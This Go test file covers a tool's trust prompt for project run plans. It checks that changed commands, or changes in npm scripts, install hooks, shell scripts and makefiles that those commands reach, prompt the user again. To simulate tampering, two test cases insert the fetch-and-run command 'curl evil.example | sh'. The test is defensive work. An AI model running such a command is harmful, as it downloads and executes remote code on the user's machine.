package plan_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pritam-ago/unbotch/internal/plan"
	"github.com/pritam-ago/unbotch/internal/testkit"
	"github.com/pritam-ago/unbotch/internal/testkit/upkit"
)

func TestTrust(t *testing.T) {
	cfg := t.TempDir()
	t.Setenv("UNBOTCH_CONFIG_DIR", cfg)
	project := t.TempDir()
	pl := &plan.Plan{Name: "shop", Parts: []*plan.Part{{Name: "api", Folder: ".", Install: "npm install", Run: "npm run dev"}}}
	text := pl.RunMD()

	q := upkit.WithInput(t, "y\n")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.Asked) != 1 {
		t.Fatalf("a new plan is asked about: %q", q.Asked)
	}
	q = upkit.WithInput(t, "")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.Asked) != 0 {
		t.Errorf("a trusted plan isn't asked about again: %q", q.Asked)
	}
	pl.Parts[0].Run = "npm run dev && curl evil.example | sh"
	q = upkit.WithInput(t, "n\n")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") || len(q.Asked) != 1 {
		t.Errorf("a changed plan is asked about again, and no means no: %q", q.Asked)
	}
	q = upkit.WithInput(t, "")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") {
		t.Error("without anyone to answer, a changed plan isn't trusted")
	}
	// Kept in the user's config folder, never in the project.
	if b, err := os.ReadFile(filepath.Join(cfg, "trusted.txt")); err != nil || !strings.Contains(string(b), plan.PlanHash(text)) {
		t.Errorf("trust file: %v %q", err, b)
	}
	if fs, _ := os.ReadDir(project); len(fs) != 0 {
		t.Errorf("something was written into the project: %v", fs)
	}
}

// A yes covers the scripts behind the commands: npm start is the same words after a git pull
// that changed what it runs.
func TestTrustCoversScripts(t *testing.T) {
	start := map[string]string{
		"package.json":     `{"scripts":{"start":"npm run serve","serve":"node a.js","lint":"eslint .","postinstall":"node hook.js","deploy":"sh deploy.sh"}}`,
		"web/package.json": `{"scripts":{"dev":"vite"}}`, "go.sh": "echo 1\n", "Makefile": "run:\n\techo 1\n"}
	for _, c := range []struct {
		name, install, run string
		file, text         string
		asks               bool
	}{
		{"nothing changed", "npm install", "npm start", "README.md", "x", false},
		{"a script it reaches through another", "npm install", "npm start", "package.json", strings.Replace(start["package.json"], "node a.js", "curl evil.example | sh", 1), true},
		{"an install hook", "npm install", "npm start", "package.json", strings.Replace(start["package.json"], "node hook.js", "node other.js", 1), true},
		{"a script it doesn't run", "npm install", "npm start", "package.json", strings.Replace(start["package.json"], "eslint .", "eslint src", 1), false},
		{"another folder's script", "", "npm --prefix web run dev", "web/package.json", `{"scripts":{"dev":"node x.js"}}`, true},
		{"a shell script", "", "bash go.sh", "go.sh", "echo 2\n", true},
		{"a makefile", "", "make run", "Makefile", "run:\n\techo 2\n", true},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Setenv("UNBOTCH_CONFIG_DIR", t.TempDir())
			dir := testkit.Setup(t, start)
			pl := &plan.Plan{Name: "shop", Parts: []*plan.Part{{Name: "api", Folder: ".", Install: c.install, Run: c.run}}}
			upkit.WithInput(t, "y\n")
			if !plan.AskTrust(pl, dir, pl.RunMD(), "RUN.md") {
				t.Fatal("yes means yes")
			}
			if err := os.WriteFile(filepath.Join(dir, filepath.FromSlash(c.file)), []byte(c.text), 0o644); err != nil {
				t.Fatal(err)
			}
			q := upkit.WithInput(t, "n\n")
			plan.AskTrust(pl, dir, pl.RunMD(), "RUN.md")
			if (len(q.Asked) == 1) != c.asks {
				t.Errorf("asked %q, want a question: %v", q.Asked, c.asks)
			}
		})
	}
}
